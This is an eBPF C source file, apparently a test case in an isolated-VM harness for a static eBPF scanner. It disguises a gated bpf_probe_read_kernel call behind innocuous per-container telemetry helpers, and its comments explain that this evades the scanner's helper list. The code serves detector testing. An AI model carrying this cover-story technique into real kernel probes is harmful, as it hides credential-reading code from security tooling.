/*
 * ns_target_frontend.bpf.c — EVASION (Chain F: namespaced-targeting front-end).
 * A multi-helper TARGET-SELECTION chain prepended to a read, built entirely from benign-looking
 * metric helpers so the program reads like per-container telemetry:
 *   bpf_get_ns_current_pid_tgid #120   namespace-aware pid (which container)
 *   bpf_get_current_comm        #16    process name
 *   bpf_get_current_cgroup_id   #80    cgroup / container id
 *   [gate: only proceed for the chosen target]
 *   bpf_probe_read_kernel       #113   the actual read, once selected
 * None of #120/#16/#80/#113 are on static-scan's set, and #113 is at a tracepoint (non-return),
 * so nothing fires. Scans missed. Point: the chaining here is in the TARGETING — the front-end
 * gives the program a plausible benign cover story while gating a kernel read.
 *
 * Helper-id map (preserved EXACTLY by the rewrite; pre-rewrite row: missed/caught —
 * the D3 catch is any-attach kread #113):
 *   #120, #16, #80, #113 — same four calls, same order.
 * Section preserved EXACTLY: tracepoint/syscalls/sys_enter_openat.
 *
 * CO-RE rewrite: includes "vmlinux-local.h" (6.8 BTF snapshot). The gate moves off the
 * classic `const volatile target_cgid` (a rodata param the deed harness cannot patch —
 * the driver sets no object rodata at runtime; the parameter is dropped, which is
 * scanner-invisible) onto the harness worker: comm == "nsworker" AND a non-zero
 * cgroup id — a real target-selection gate, same shape.
 *
 * DEED (manifest isolated-vm/deed/manifests/read-credentials/ns_target_frontend.manifest.json):
 * trigger /root/deed/triggers/credentials.sh nsfrontend — the worker (python3) renames
 * its comm to "nsworker" and openat()s the plant file with the canary flags 0x641.
 * This program collects the telemetry tuple (ns pid, comm, cgroup id), gates on the
 * worker, and kernel-reads (#113) the ctx args window — the selected read. Verified:
 * the .data stash shows "nsworker", a non-zero cgroup id, and the canary flags bytes
 * 41 06 (credentials.sh verify-nsfrontend).
 *
 * Build: clang -O2 -g -target bpf -D__TARGET_ARCH_x86 -I<isolated-vm/build> -c ns_target_frontend.bpf.c -o ns_target_frontend.bpf.o
 */
#include "vmlinux-local.h"

static long (*bpf_get_ns_current_pid_tgid)(unsigned long dev, unsigned long ino,
                                          void *nsdata, unsigned int size) = (void *)120;
static long (*bpf_get_current_comm)(void *buf, unsigned int size) = (void *)16;
static unsigned long (*bpf_get_current_cgroup_id)(void) = (void *)80;
static long (*bpf_probe_read_kernel)(void *dst, unsigned int size,
                                     const void *unsafe_ptr) = (void *)113;

/* deed stash — libbpf global-data map; plain stores, no helper calls added */
unsigned long deed_nspid[2] = {0xdeadbeef};
char deed_comm[16] = "UNSET";
unsigned long deed_cgid = 0xdeadbeef;
unsigned long deed_flags = 0xdeadbeef;
unsigned long deed_hit = 0;

__attribute__((section("tracepoint/syscalls/sys_enter_openat"), used))
int ns_target(void *ctx)
{
	struct trace_event_raw_sys_enter *e = ctx;
	unsigned long nsinfo[2], cgid;
	char comm[16], window[48];
	int i;

	bpf_get_ns_current_pid_tgid(0, 0, nsinfo, sizeof(nsinfo)); /* 120 — ns pid */
	bpf_get_current_comm(comm, sizeof(comm));                 /* 16  — comm */
	cgid = bpf_get_current_cgroup_id();                       /* 80  — cgroup id */

	/* gate: the harness worker, and a real (non-zero) cgroup (byte compare) */
	if (!cgid)
		return 0;
	for (i = 0; i < 9; i++)                          /* "nsworker" + NUL */
		if (comm[i] != "nsworker"[i])
			return 0;
	if (e->args[2] != 0x641)                          /* canary flags (typed load) */
		return 0;

	/* 113 — the selected read: the ctx args window (kernel memory) */
	bpf_probe_read_kernel(window, sizeof(window), &e->args[0]);

	deed_nspid[0] = nsinfo[0]; deed_nspid[1] = nsinfo[1];
	for (i = 0; i < 16; i++)
		deed_comm[i] = comm[i];
	deed_cgid = cgid;
	deed_flags = e->args[2];
	deed_hit = 1;
	return 0;
}
char _license[] __attribute__((section("license"), used)) = "GPL";
